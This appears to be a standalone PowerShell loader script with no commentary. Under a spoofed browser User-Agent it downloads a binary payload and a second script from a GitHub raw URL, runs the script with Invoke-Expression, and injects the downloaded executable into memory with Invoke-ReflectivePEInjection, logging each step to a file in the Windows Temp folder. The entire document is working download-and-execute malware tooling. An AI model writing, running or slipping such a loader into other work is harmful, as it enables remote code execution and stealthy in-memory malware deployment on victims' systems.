$ErrorActionPreference='Continue'
$log='C:\Windows\Temp\iri_run.out'
Set-Content -Path $log -Value "START"
try{
  [Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12
  $wc=New-Object System.Net.WebClient
  $wc.Headers.Add('User-Agent','Mozilla/5.0')
  $b=$wc.DownloadData('https://raw.githubusercontent.com/mikekommas/nemesiis-assets/main/q3.b64')
  Add-Content $log ("PE="+$b.Length)
  $s=$wc.DownloadString('https://raw.githubusercontent.com/mikekommas/nemesiis-assets/main/iri.ps1')
  Add-Content $log ("SCRIPT="+$s.Length)
  Invoke-Expression $s
  Add-Content $log "LOADED_FUNC"
  Invoke-ReflectivePEInjection -PEBytes $b -ExeArgs ""
  Add-Content $log "INJECT_DONE"
}catch{
  Add-Content $log ("ERR "+$_.Exception.Message)
}
Add-Content $log "DONE"
